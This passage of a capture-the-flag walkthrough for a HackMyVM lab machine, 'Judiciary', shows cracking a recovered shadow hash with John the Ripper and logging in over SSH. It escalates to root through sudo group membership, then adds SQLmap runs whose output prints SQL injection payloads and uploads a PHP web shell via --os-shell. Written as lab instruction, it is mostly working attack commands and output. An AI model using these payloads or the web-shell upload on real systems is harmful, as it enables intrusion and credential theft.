⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⡆⠀⠀⠀⠀⢿⠁⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀ ╔╦╗┬─┐┌─┐┌─┐  ┬┌┐┌┌┬┐┌─┐  ┌─┐┬ ┬┌─┐┌┬┐┌─┐┬ ┬
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢰⣧⠀⠀⠀⠀⠸⡀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀  ║ ├┬┘├┤ ├┤   ││││ │ │ │  └─┐├─┤├─┤ │││ ││││
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢀⡼⠁⠀⠀⠀⠀⠈⣇⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀  ╩ ┴└─└─┘└─┘  ┴┘└┘ ┴ └─┘  └─┘┴ ┴┴ ┴─┴┘└─┘└┴┘
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣠⡴⠒⢋⣁⡀⠀⠀⠀⠀⠀⠘⠢⢄⣀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠉⠉⠉⠉⠁⠉⠙⠒⠤⣘⣗⠒⠒⠒⠚⠛⠃⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⡄⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
    
[+] Successfully reconstructed shadow file saved to: shadow.txt

```
By scanning the indentation layers and parsing the multi-line branches, the utility merges the broken sub-nodes back into a flat, production-ready `/etc/shadow` formatting. With the full yescrypt hashes reconstructed into clean strings, we can seamlessly pass `shadow.txt` into our cracking rigs to recover the system credentials and seal our absolute root conquest.

With our newly reconstructed `shadow.txt` file safely parsed by the utility, we feed the clean strings directly into **John the Ripper**. We explicitly set the module format to `--format=crypt` and point it to the standard `rockyou.txt` dictionary file.
```bash
┌──(emvee㉿kali)-[~/Documents/Judiciary]
└─$ john --format=crypt --wordlist=/usr/share/wordlists/rockyou.txt shadow.txt
Warning: hash encoding string length 33, type id $y
appears to be unsupported on this system; will not load such hashes.
Warning: hash encoding string length 72, type id $y
appears to be unsupported on this system; will not load such hashes.
Warning: hash encoding string length 55, type id $y
appears to be unsupported on this system; will not load such hashes.
Using default input encoding: UTF-8
Loaded 1 password hash (crypt, generic crypt(3) [?/64])
Cost 1 (algorithm [1:descrypt 2:md5crypt 3:sunmd5 4:bcrypt 5:sha256crypt 6:sha512crypt]) is 0 for all loaded hashes
Cost 2 (algorithm specific iterations) is 1 for all loaded hashes
Will run 8 OpenMP threads
Press 'q' or Ctrl-C to abort, almost any other key for status
justice          (suedoe)     
1g 0:00:00:27 DONE (2026-10-04 20:01) 0.03589g/s 44.79p/s 44.79c/s 44.79C/s 753951..shirley
Use the "--show" option to display all of the cracked passwords reliably
Session completed. 

```
John notes a few environment warnings regarding the high-entropy formatting lengths of specific administrative strings (`mlaw`, `jcase`), which our testing rig's library skipping flags ignore. However, it successfully hooks and loads a highly vulnerable hash associated with the user profile **`suedoe`**. After evaluating the combinations for roughly 27 seconds, the engine hits a direct dictionary match:
- **Cracked Account:** `suedoe`
- **Cleartext Password:** `justice`

Now that we possess valid credentials, we can abandon the fragile web shell environment completely. We store the destination parameters into a local shell variable and initiate a stable, interactive SSH connection straight into judiciary.
```bash
┌──(emvee㉿kali)-[~/Documents/Judiciary]
└─$ ip=10.0.2.29

┌──(emvee㉿kali)-[~/Documents/Judiciary]
└─$ ssh suedoe@$ip
suedoe@10.0.2.29's password: 
Welcome to Ubuntu 26.04.1 LTS (GNU/Linux 7.0.0-34-generic x86_64)

 * Documentation:  https://docs.ubuntu.com
 * Management:     https://landscape.canonical.com
 * Support:        https://ubuntu.com/pro

 System information as of Mon Oct  5 07:41:09 PM UTC 2026

  System load:  0.03               Processes:               165
  Usage of /:   50.2% of 11.21GB   Users logged in:         0
  Memory usage: 13%                IPv4 address for enp0s3: 10.0.2.29
  Swap usage:   0%

 * Canonical Workshop gives developers fast, composable, reproducible, and
   secure developer environments that are perfect for agentic workflows.

   https://ubuntu.com/workshop

Expanded Security Maintenance for Applications is not enabled.

35 updates can be applied immediately.
To see these additional updates run: apt list --upgradable

Enable ESM Apps to receive additional future security updates.
See https://ubuntu.com/esm or run: sudo pro status


Last login: Mon Oct  5 19:20:19 2026 from 10.0.2.3
suedoe@judiciary:~$ 


```
The system accepts our credentials and drops us into a full, authenticated bash prompt on **`judiciary`**. We are no longer limited by the web application's sandboxing rules. We have officially pivoted onto the local Linux subsystem as a standard user (`suedoe`), positioning us perfectly to execute our final privilege escalation maneuvers to seize absolute root dominance over the judiciary sytem.

Now firmly established within a native Secure Shell session, we run standard audit diagnostics (`whoami; id; hostname; ip a`) to document our environment parameters and pull the initial objective file, `user.txt`.
```bash
suedoe@judiciary:~$ whoami;id;hostname;ip a; cat user.txt
suedoe
uid=1000(suedoe) gid=1000(suedoe) groups=1000(suedoe),4(adm),24(cdrom),27(sudo),30(dip),46(plugdev),100(users)
judiciary
1: lo: <LOOPBACK,UP,LOWER_UP> mtu 65536 qdisc noqueue state UNKNOWN group default qlen 1000
    link/loopback 00:00:00:00:00:00 brd 00:00:00:00:00:00
    inet 127.0.0.1/8 scope host lo
       valid_lft forever preferred_lft forever
    inet6 ::1/128 scope host noprefixroute 
       valid_lft forever preferred_lft forever
2: enp0s3: <BROADCAST,MULTICAST,UP,LOWER_UP> mtu 1500 qdisc pfifo_fast state UP group default qlen 1000
    link/ether 08:00:27:0a:7c:ae brd ff:ff:ff:ff:ff:ff
    altname enx0800270a7cae
    inet 10.0.2.29/24 metric 100 brd 10.0.2.255 scope global dynamic enp0s3
       valid_lft 437sec preferred_lft 437sec
    inet6 fe80::a00:27ff:fe0a:7cae/64 scope link proto kernel_ll 
       valid_lft forever preferred_lft forever

                                                                 
                           +####-  +#                            
                      +## ##  # +++ +######                      
                   ###+ +###-#####        ####                   
                 ###    ## #######                               
               ###       ## #####          ##+#+ #               
             #+#      ##### ###           #   #  ###             
            ###      ###   #####        +#    #    ##            
           +#+       ++ ######### +    +##    #     ##           
          +##   +    + #####   .+ ## +###     #      ##          
          ##   +  ###+ #### ###+ ### +#+ +  ++### .  +#+         
         ##     # .#   ##  ########       ##     #    ##         
         ##           +#    ##### +              .#   ##         
         ##          +##     ## ###                   ##+        
         ##          ##      #######     #  #   -     ###        
         ##         ##      #####+##             - +  +#+        
         ##         ##     ##### #+##    ####    ++   ##         
         ###    #  ##      #######  #+                ##         
          ##     ++#       ###++## ###               ##          
           ##     ###  #   ###+##  ##+              +#+          
            ##     # ##   ###### + ####            ###           
             ###    ####  ##### # ### #     ###   ##             
              +##       ## ##+### ##  #  # #+   ###              
                #        ##. ### ### -#   +   ###                
                       ### ##  ##### +# #- #+##                  
                     ##+     ##  +#  ##   #+                     
                         ###   ###   ##                          
                              -  ###                           
        
         ██╗██╗   ██╗██████╗ ██╗ ██████╗██╗ █████╗ ██████╗ ██╗   ██╗
         ██║██║   ██║██╔══██╗██║██╔════╝██║██╔══██╗██╔══██╗╚██╗ ██╔╝
         ██║██║   ██║██║  ██║██║██║     ██║███████║██████╔╝ ╚████╔╝ 
    ██   ██║██║   ██║██║  ██║██║██║     ██║██╔══██║██╔══██╗  ╚██╔╝  
    ╚█████╔╝╚██████╔╝██████╔╝██║╚██████╗██║██║  ██║██║  ██║   ██║   
     ╚════╝  ╚═════╝ ╚═════╝ ╚═╝ ╚═════╝╚═╝╚═╝  ╚═╝╚═╝  ╚═╝   ╚═╝   
                                                           
                HMV{HERE IS THE USER FLAG}

```

The user flag is captured! Looking closely at our group permissions mapped by the `id` binary, we spot an immediate path forward: `27(sudo)`. The system administrator inadvertently left `suedoe` inside the privileged administrative group, meaning our final leap to total system dominance requires no further complex exploitation vectors.

With our environment mapped and our user flag logged, we invoke our administrative rights to transition out of the unprivileged ecosystem completely. We trigger `sudo su`, authenticate using our cracked credential (`justice`), and navigate directly to the root operator's core directory.

```bash
suedoe@judiciary:~$ sudo su
[sudo: authenticate] Password:        
root@judiciary:/home/suedoe# cd ~
root@judiciary:~# whoami;id;hostname;ip a;cat root.txt
root
uid=0(root) gid=0(root) groups=0(root)
judiciary
1: lo: <LOOPBACK,UP,LOWER_UP> mtu 65536 qdisc noqueue state UNKNOWN group default qlen 1000
    link/loopback 00:00:00:00:00:00 brd 00:00:00:00:00:00
    inet 127.0.0.1/8 scope host lo
       valid_lft forever preferred_lft forever
    inet6 ::1/128 scope host noprefixroute 
       valid_lft forever preferred_lft forever
2: enp0s3: <BROADCAST,MULTICAST,UP,LOWER_UP> mtu 1500 qdisc pfifo_fast state UP group default qlen 1000
    link/ether 08:00:27:0a:7c:ae brd ff:ff:ff:ff:ff:ff
    altname enx0800270a7cae
    inet 10.0.2.29/24 metric 100 brd 10.0.2.255 scope global dynamic enp0s3
       valid_lft 354sec preferred_lft 354sec
    inet6 fe80::a00:27ff:fe0a:7cae/64 scope link proto kernel_ll 
       valid_lft forever preferred_lft forever
                                                                 
                           +####-  +#                            
                      +## ##  # +++ +######                      
                   ###+ +###-#####        ####                   
                 ###    ## #######                               
               ###       ## #####          ##+#+ #               
             #+#      ##### ###           #   #  ###             
            ###      ###   #####        +#    #    ##            
           +#+       ++ ######### +    +##    #     ##           
          +##   +    + #####   .+ ## +###     #      ##          
          ##   +  ###+ #### ###+ ### +#+ +  ++### .  +#+         
         ##     # .#   ##  ########       ##     #    ##         
         ##           +#    ##### +              .#   ##         
         ##          +##     ## ###                   ##+        
         ##          ##      #######     #  #   -     ###        
         ##         ##      #####+##             - +  +#+        
         ##         ##     ##### #+##    ####    ++   ##         
         ###    #  ##      #######  #+                ##         
          ##     ++#       ###++## ###               ##          
           ##     ###  #   ###+##  ##+              +#+          
            ##     # ##   ###### + ####            ###           
             ###    ####  ##### # ### #     ###   ##             
              +##       ## ##+### ##  #  # #+   ###              
                #        ##. ### ### -#   +   ###                
                       ### ##  ##### +# #- #+##                  
                     ##+     ##  +#  ##   #+                     
                         ###   ###   ##                          
                              -  ###                           
        
         ██╗██╗   ██╗██████╗ ██╗ ██████╗██╗ █████╗ ██████╗ ██╗   ██╗
         ██║██║   ██║██╔══██╗██║██╔════╝██║██╔══██╗██╔══██╗╚██╗ ██╔╝
         ██║██║   ██║██║  ██║██║██║     ██║███████║██████╔╝ ╚████╔╝ 
    ██   ██║██║   ██║██║  ██║██║██║     ██║██╔══██║██╔══██╗  ╚██╔╝  
    ╚█████╔╝╚██████╔╝██████╔╝██║╚██████╗██║██║  ██║██║  ██║   ██║   
     ╚════╝  ╚═════╝ ╚═════╝ ╚═╝ ╚═════╝╚═╝╚═╝  ╚═╝╚═╝  ╚═╝   ╚═╝   
                                                                      
    HMV{HERE IS THE ROOT FLAG}
root@judiciary:~# 

```

System compromised. The root flag is officially secured under `uid=0`.

From an OSINT exploration of court schedules, an intelligent dictionary attack targeting legal terminology, a customized SQL Injection to write files to a disk and then reconstructing fragmented hashes from `/etc/shadow` via a misconfigured SUID binary, **Judiciary.hmv** has been completely compromised.

## Alternative with SQLmap
While our primary walk-through focused on manual exploitation to bypass application structures, this vulnerability can also be fully audited and exploited using **SQLmap**. To replicate this automated approach, we first intercept the vulnerable search query using Burp Suite and save the raw HTTP GET request into a local text file named `req`.

With the session headers, authentication cookies, and request mapping saved, we invoke SQLmap using maximum aggressive detection flags to isolate the flaw.

```bash
┌──(emvee㉿kali)-[~/Documents/Judiciary]
└─$ sqlmap -r req --level=5 --risk=3 
        ___
       __H__
 ___ ___[,]_____ ___ ___  {1.10.2#stable}
|_ -| . [(]     | .'| . |
|___|_  [.]_|_|_|__,|  _|
      |_|V...       |_|   https://sqlmap.org

[!] legal disclaimer: Usage of sqlmap for attacking targets without prior mutual consent is illegal. It is the end user's responsibility to obey all applicable local, state and federal laws. Developers assume no liability and are not responsible for any misuse or damage caused by this program

[*] starting @ 22:08:08 /2026-10-05/

[22:08:08] [INFO] parsing HTTP request from 'req'
it appears that provided value for GET parameter 'search' has boundaries. Do you want to inject inside? (''or 1 %3D 1 %3B* -- - ') [y/N] y
[22:08:13] [INFO] testing connection to the target URL
[22:08:13] [INFO] checking if the target is protected by some kind of WAF/IPS
[22:08:13] [INFO] testing if the target URL content is stable
[22:08:13] [INFO] target URL content is stable
[22:08:13] [INFO] testing if GET parameter 'search' is dynamic
[22:08:13] [INFO] GET parameter 'search' appears to be dynamic
[22:08:13] [WARNING] heuristic (basic) test shows that GET parameter 'search' might not be injectable
[22:08:13] [INFO] testing for SQL injection on GET parameter 'search'
[22:08:13] [INFO] testing 'AND boolean-based blind - WHERE or HAVING clause'
[22:08:14] [INFO] testing 'OR boolean-based blind - WHERE or HAVING clause'
[22:08:14] [WARNING] reflective value(s) found and filtering out
[22:08:14] [INFO] testing 'OR boolean-based blind - WHERE or HAVING clause (NOT)'
[22:08:15] [INFO] testing 'AND boolean-based blind - WHERE or HAVING clause (subquery - comment)'
[22:08:15] [INFO] testing 'OR boolean-based blind - WHERE or HAVING clause (subquery - comment)'
[22:08:15] [INFO] testing 'AND boolean-based blind - WHERE or HAVING clause (comment)'
[22:08:16] [INFO] testing 'OR boolean-based blind - WHERE or HAVING clause (comment)'
[22:08:16] [INFO] testing 'OR boolean-based blind - WHERE or HAVING clause (NOT - comment)'
[22:08:16] [INFO] testing 'AND boolean-based blind - WHERE or HAVING clause (MySQL comment)'
[22:08:16] [INFO] testing 'OR boolean-based blind - WHERE or HAVING clause (MySQL comment)'
[22:08:16] [INFO] testing 'OR boolean-based blind - WHERE or HAVING clause (NOT - MySQL comment)'
[22:08:16] [INFO] testing 'AND boolean-based blind - WHERE or HAVING clause (Microsoft Access comment)'
[22:08:17] [INFO] testing 'OR boolean-based blind - WHERE or HAVING clause (Microsoft Access comment)'
[22:08:17] [INFO] testing 'MySQL RLIKE boolean-based blind - WHERE, HAVING, ORDER BY or GROUP BY clause'
[22:08:17] [INFO] testing 'MySQL AND boolean-based blind - WHERE, HAVING, ORDER BY or GROUP BY clause (MAKE_SET)'
[22:08:18] [INFO] testing 'MySQL OR boolean-based blind - WHERE, HAVING, ORDER BY or GROUP BY clause (MAKE_SET)'
[22:08:18] [INFO] testing 'MySQL AND boolean-based blind - WHERE, HAVING, ORDER BY or GROUP BY clause (ELT)'
[22:08:18] [INFO] testing 'MySQL OR boolean-based blind - WHERE, HAVING, ORDER BY or GROUP BY clause (ELT)'
[22:08:19] [INFO] testing 'MySQL AND boolean-based blind - WHERE, HAVING, ORDER BY or GROUP BY clause (EXTRACTVALUE)'
[22:08:19] [INFO] testing 'MySQL OR boolean-based blind - WHERE, HAVING, ORDER BY or GROUP BY clause (EXTRACTVALUE)'
[22:08:20] [INFO] testing 'PostgreSQL AND boolean-based blind - WHERE or HAVING clause (CAST)'
[22:08:20] [INFO] testing 'PostgreSQL OR boolean-based blind - WHERE or HAVING clause (CAST)'
[22:08:21] [INFO] testing 'Oracle AND boolean-based blind - WHERE or HAVING clause (CTXSYS.DRITHSX.SN)'
[22:08:21] [INFO] testing 'Oracle OR boolean-based blind - WHERE or HAVING clause (CTXSYS.DRITHSX.SN)'
[22:08:21] [INFO] testing 'SQLite AND boolean-based blind - WHERE, HAVING, GROUP BY or HAVING clause (JSON)'
[22:08:22] [INFO] testing 'SQLite OR boolean-based blind - WHERE, HAVING, GROUP BY or HAVING clause (JSON)'
[22:08:22] [INFO] testing 'Boolean-based blind - Parameter replace (original value)'
[22:08:22] [INFO] GET parameter 'search' appears to be 'Boolean-based blind - Parameter replace (original value)' injectable (with --code=200)
[22:08:23] [INFO] heuristic (extended) test shows that the back-end DBMS could be 'MySQL' 
it looks like the back-end DBMS is 'MySQL'. Do you want to skip test payloads specific for other DBMSes? [Y/n] y
[22:08:30] [INFO] testing 'MySQL >= 5.1 AND error-based - WHERE, HAVING, ORDER BY or GROUP BY clause (EXTRACTVALUE)'
[22:08:30] [INFO] testing 'MySQL >= 5.1 OR error-based - WHERE, HAVING, ORDER BY or GROUP BY clause (EXTRACTVALUE)'
[22:08:30] [INFO] testing 'MySQL >= 5.6 AND error-based - WHERE, HAVING, ORDER BY or GROUP BY clause (GTID_SUBSET)'
[22:08:30] [INFO] testing 'MySQL >= 5.6 OR error-based - WHERE or HAVING clause (GTID_SUBSET)'
[22:08:30] [INFO] testing 'MySQL >= 5.5 AND error-based - WHERE, HAVING, ORDER BY or GROUP BY clause (BIGINT UNSIGNED)'
[22:08:30] [INFO] testing 'MySQL >= 5.5 OR error-based - WHERE or HAVING clause (BIGINT UNSIGNED)'
[22:08:30] [INFO] testing 'MySQL >= 5.5 AND error-based - WHERE, HAVING, ORDER BY or GROUP BY clause (EXP)'
[22:08:30] [INFO] testing 'MySQL >= 5.5 OR error-based - WHERE or HAVING clause (EXP)'
[22:08:30] [INFO] testing 'MySQL >= 5.7.8 AND error-based - WHERE, HAVING, ORDER BY or GROUP BY clause (JSON_KEYS)'
[22:08:30] [INFO] testing 'MySQL >= 5.7.8 OR error-based - WHERE or HAVING clause (JSON_KEYS)'
[22:08:30] [INFO] testing 'MySQL >= 5.0 AND error-based - WHERE, HAVING, ORDER BY or GROUP BY clause (FLOOR)'
[22:08:30] [INFO] testing 'MySQL >= 5.0 OR error-based - WHERE, HAVING, ORDER BY or GROUP BY clause (FLOOR)'
[22:08:30] [INFO] testing 'MySQL >= 5.1 AND error-based - WHERE, HAVING, ORDER BY or GROUP BY clause (UPDATEXML)'
[22:08:31] [INFO] testing 'MySQL >= 5.1 OR error-based - WHERE, HAVING, ORDER BY or GROUP BY clause (UPDATEXML)'
[22:08:31] [INFO] testing 'MySQL >= 4.1 AND error-based - WHERE, HAVING, ORDER BY or GROUP BY clause (FLOOR)'
[22:08:31] [INFO] testing 'MySQL >= 4.1 OR error-based - WHERE or HAVING clause (FLOOR)'
[22:08:31] [INFO] testing 'MySQL OR error-based - WHERE or HAVING clause (FLOOR)'
[22:08:31] [INFO] testing 'MySQL >= 5.1 error-based - PROCEDURE ANALYSE (EXTRACTVALUE)'
[22:08:31] [INFO] testing 'MySQL >= 5.5 error-based - Parameter replace (BIGINT UNSIGNED)'
[22:08:31] [INFO] testing 'MySQL >= 5.5 error-based - Parameter replace (EXP)'
[22:08:31] [INFO] testing 'MySQL >= 5.6 error-based - Parameter replace (GTID_SUBSET)'
[22:08:31] [INFO] testing 'MySQL >= 5.7.8 error-based - Parameter replace (JSON_KEYS)'
[22:08:31] [INFO] testing 'MySQL >= 5.0 error-based - Parameter replace (FLOOR)'
[22:08:31] [INFO] testing 'MySQL >= 5.1 error-based - Parameter replace (UPDATEXML)'
[22:08:31] [INFO] testing 'MySQL >= 5.1 error-based - Parameter replace (EXTRACTVALUE)'
[22:08:31] [INFO] testing 'MySQL >= 5.5 error-based - ORDER BY, GROUP BY clause (BIGINT UNSIGNED)'
[22:08:31] [INFO] testing 'MySQL >= 5.5 error-based - ORDER BY, GROUP BY clause (EXP)'
[22:08:31] [INFO] testing 'MySQL >= 5.6 error-based - ORDER BY, GROUP BY clause (GTID_SUBSET)'
[22:08:31] [INFO] testing 'MySQL >= 5.7.8 error-based - ORDER BY, GROUP BY clause (JSON_KEYS)'
[22:08:31] [INFO] testing 'MySQL >= 5.0 error-based - ORDER BY, GROUP BY clause (FLOOR)'
[22:08:31] [INFO] testing 'MySQL >= 5.1 error-based - ORDER BY, GROUP BY clause (EXTRACTVALUE)'
[22:08:31] [INFO] testing 'MySQL >= 5.1 error-based - ORDER BY, GROUP BY clause (UPDATEXML)'
[22:08:31] [INFO] testing 'MySQL >= 4.1 error-based - ORDER BY, GROUP BY clause (FLOOR)'
[22:08:31] [INFO] testing 'Generic inline queries'
[22:08:31] [INFO] testing 'MySQL inline queries'
[22:08:31] [INFO] testing 'MySQL >= 5.0.12 stacked queries (comment)'
[22:08:31] [INFO] testing 'MySQL >= 5.0.12 stacked queries'
[22:08:31] [INFO] testing 'MySQL >= 5.0.12 stacked queries (query SLEEP - comment)'
[22:08:31] [INFO] testing 'MySQL >= 5.0.12 stacked queries (query SLEEP)'
[22:08:31] [INFO] testing 'MySQL < 5.0.12 stacked queries (BENCHMARK - comment)'
[22:08:31] [INFO] testing 'MySQL < 5.0.12 stacked queries (BENCHMARK)'
[22:08:31] [INFO] testing 'MySQL >= 5.0.12 AND time-based blind (query SLEEP)'
[22:08:31] [INFO] testing 'MySQL >= 5.0.12 OR time-based blind (query SLEEP)'
[22:08:31] [INFO] testing 'MySQL >= 5.0.12 AND time-based blind (SLEEP)'
[22:08:31] [INFO] testing 'MySQL >= 5.0.12 OR time-based blind (SLEEP)'
[22:08:31] [INFO] testing 'MySQL >= 5.0.12 AND time-based blind (SLEEP - comment)'
[22:08:31] [INFO] testing 'MySQL >= 5.0.12 OR time-based blind (SLEEP - comment)'
[22:08:31] [INFO] testing 'MySQL >= 5.0.12 AND time-based blind (query SLEEP - comment)'
[22:08:31] [INFO] testing 'MySQL >= 5.0.12 OR time-based blind (query SLEEP - comment)'
[22:08:31] [INFO] testing 'MySQL < 5.0.12 AND time-based blind (BENCHMARK)'
[22:08:31] [INFO] testing 'MySQL > 5.0.12 AND time-based blind (heavy query)'
[22:08:31] [INFO] testing 'MySQL < 5.0.12 OR time-based blind (BENCHMARK)'
[22:08:31] [INFO] testing 'MySQL > 5.0.12 OR time-based blind (heavy query)'
[22:08:31] [INFO] testing 'MySQL < 5.0.12 AND time-based blind (BENCHMARK - comment)'
[22:08:31] [INFO] testing 'MySQL > 5.0.12 AND time-based blind (heavy query - comment)'
[22:08:31] [INFO] testing 'MySQL < 5.0.12 OR time-based blind (BENCHMARK - comment)'
[22:08:31] [INFO] testing 'MySQL > 5.0.12 OR time-based blind (heavy query - comment)'
[22:08:31] [INFO] testing 'MySQL >= 5.0.12 RLIKE time-based blind'
[22:08:31] [INFO] testing 'MySQL >= 5.0.12 RLIKE time-based blind (comment)'
[22:08:31] [INFO] testing 'MySQL >= 5.0.12 RLIKE time-based blind (query SLEEP)'
[22:08:31] [INFO] testing 'MySQL >= 5.0.12 RLIKE time-based blind (query SLEEP - comment)'
[22:08:31] [INFO] testing 'MySQL AND time-based blind (ELT)'
[22:08:31] [INFO] testing 'MySQL OR time-based blind (ELT)'
[22:08:31] [INFO] testing 'MySQL AND time-based blind (ELT - comment)'
[22:08:31] [INFO] testing 'MySQL OR time-based blind (ELT - comment)'
[22:08:31] [INFO] testing 'MySQL >= 5.1 time-based blind (heavy query) - PROCEDURE ANALYSE (EXTRACTVALUE)'
[22:08:31] [INFO] testing 'MySQL >= 5.1 time-based blind (heavy query - comment) - PROCEDURE ANALYSE (EXTRACTVALUE)'
[22:08:31] [INFO] testing 'MySQL >= 5.0.12 time-based blind - Parameter replace'
[22:08:31] [INFO] testing 'MySQL >= 5.0.12 time-based blind - Parameter replace (substraction)'
[22:08:41] [INFO] GET parameter 'search' appears to be 'MySQL >= 5.0.12 time-based blind - Parameter replace (substraction)' injectable 
[22:08:41] [INFO] testing 'Generic UNION query (NULL) - 1 to 20 columns'
[22:08:41] [INFO] automatically extending ranges for UNION query injection technique tests as there is at least one other (potential) technique found
[22:08:41] [INFO] testing 'Generic UNION query (random number) - 1 to 20 columns'
[22:08:41] [INFO] 'ORDER BY' technique appears to be usable. This should reduce the time needed to find the right number of query columns. Automatically extending the range for current UNION query injection technique test
[22:08:41] [INFO] target URL appears to have 2 columns in query
[22:08:41] [INFO] GET parameter 'search' is 'Generic UNION query (random number) - 1 to 20 columns' injectable
GET parameter 'search' is vulnerable. Do you want to keep testing the others (if any)? [y/N] n
sqlmap identified the following injection point(s) with a total of 1742 HTTP(s) requests:
---
Parameter: search (GET)
    Type: boolean-based blind
    Title: Boolean-based blind - Parameter replace (original value)
    Payload: search='or 1 = 1 %(SELECT (CASE WHEN (5343=5343) THEN '3B' ELSE (SELECT 2289 UNION SELECT 1150) END)) -- - 

    Type: time-based blind
    Title: MySQL >= 5.0.12 time-based blind - Parameter replace (substraction)
    Payload: search='or 1 = 1 %(SELECT 9243 FROM (SELECT(SLEEP(5)))IoIK) -- - 

    Type: UNION query
    Title: Generic UNION query (random number) - 2 columns
    Payload: search='or 1 = 1 %-2632 UNION ALL SELECT 9379,CONCAT(0x717a6a6b71,0x62504451484650457377764c41547571764f426c6d61504859557451757a6777654c464647667a73,0x71716b6a71)-- - -- -
---
[22:09:14] [INFO] the back-end DBMS is MySQL
web server operating system: Linux Ubuntu
web application technology: Apache 2.4.66
back-end DBMS: MySQL >= 5.0.12 (MariaDB fork)
[22:09:14] [WARNING] HTTP error codes detected during run:
500 (Internal Server Error) - 1695 times
[22:09:14] [INFO] fetched data logged to text files under '/home/emvee/.local/share/sqlmap/output/10.0.2.29'
[22:09:14] [WARNING] your sqlmap version is outdated

[*] ending @ 22:09:14 /2026-10-05/

```

In our manual analysis, we established that the application architecture allowed us to drop a reverse shell directly into the writeable location `/var/www/html/uploads/`. Rather than formatting manual hexadecimal payloads, we can command **SQLmap** to automate this entire exploit staging sequence using the high-impact **`--os-shell`** argument.

When invoked, this directive leverages our identified file write access vectors to upload an automated staging file and a final web shell back into the system's web root. We point the engine directly at our raw parameter dump.

```bash
┌──(emvee㉿kali)-[~/Documents/Judiciary]
└─$ sqlmap -r req --level=5 --risk=3 --os-shell
        ___
       __H__                                                         
 ___ ___[.]_____ ___ ___  {1.10.2#stable}                             
|_ -| . [)]     | .'| . |                                             
|___|_  [']_|_|_|__,|  _|                                             
      |_|V...       |_|   https://sqlmap.org                                                                                                                                                                                                

[!] legal disclaimer: Usage of sqlmap for attacking targets without prior mutual consent is illegal. It is the end user's responsibility to obey all applicable local, state and federal laws. Developers assume no liability and are not responsible for any misuse or damage caused by this program

[*] starting @ 22:12:07 /2026-10-05/

[22:12:07] [INFO] parsing HTTP request from 'req'
it appears that provided value for GET parameter 'search' has boundaries. Do you want to inject inside? (''or 1 %3D 1 %3B* -- - ') [y/N] y
[22:12:11] [INFO] resuming back-end DBMS 'mysql' 
[22:12:11] [INFO] testing connection to the target URL
sqlmap resumed the following injection point(s) from stored session:
---
Parameter: search (GET)
    Type: boolean-based blind
    Title: Boolean-based blind - Parameter replace (original value)
    Payload: search='or 1 = 1 %(SELECT (CASE WHEN (5343=5343) THEN '3B' ELSE (SELECT 2289 UNION SELECT 1150) END)) -- - 

    Type: time-based blind
    Title: MySQL >= 5.0.12 time-based blind - Parameter replace (substraction)
    Payload: search='or 1 = 1 %(SELECT 9243 FROM (SELECT(SLEEP(5)))IoIK) -- - 

    Type: UNION query
    Title: Generic UNION query (random number) - 2 columns
    Payload: search='or 1 = 1 %-2632 UNION ALL SELECT 9379,CONCAT(0x717a6a6b71,0x62504451484650457377764c41547571764f426c6d61504859557451757a6777654c464647667a73,0x71716b6a71)-- - -- -
---
[22:12:11] [INFO] the back-end DBMS is MySQL
web server operating system: Linux Ubuntu
web application technology: Apache 2.4.66
back-end DBMS: MySQL >= 5.0.12 (MariaDB fork)
[22:12:11] [INFO] going to use a web backdoor for command prompt
[22:12:11] [INFO] fingerprinting the back-end DBMS operating system
[22:12:11] [INFO] the back-end DBMS operating system is Linux
which web application language does the web server support?
[1] ASP
[2] ASPX
[3] CFM
[4] JSP
[5] PHP (default)
> 5
do you want sqlmap to further try to provoke the full path disclosure? [Y/n] n
[22:12:18] [WARNING] unable to automatically retrieve the web server document root
what do you want to use for writable directory?
[1] common location(s) ('/var/www/, /var/www/html, /var/www/htdocs, /usr/local/apache2/htdocs, /usr/local/www/data, /var/apache2/htdocs, /var/www/nginx-default, /srv/www/htdocs, /usr/local/var/www, /usr/share/nginx/html') (default)
[2] custom location(s)
[3] custom directory list file
[4] brute force search
> 2
please provide a comma separate list of absolute directory paths: /var/www/html/uploads/
[22:12:32] [WARNING] unable to automatically parse any web server path
[22:12:32] [INFO] trying to upload the file stager on '/var/www/html/uploads/' via LIMIT 'LINES TERMINATED BY' method
[22:12:32] [WARNING] reflective value(s) found and filtering out
[22:12:32] [INFO] the file stager has been successfully uploaded on '/var/www/html/uploads/' - http://10.0.2.29:80/uploads/tmpunxez.php
[22:12:32] [INFO] the backdoor has been successfully uploaded on '/var/www/html/uploads/' - http://10.0.2.29:80/uploads/tmpbhtps.php
[22:12:32] [INFO] calling OS shell. To quit type 'x' or 'q' and press ENTER
os-shell> whoami
do you want to retrieve the command standard output? [Y/n/a] y
command standard output: 'www-data'
os-shell> 

```
As shown we have now a shell as `www-data` in SQLmap.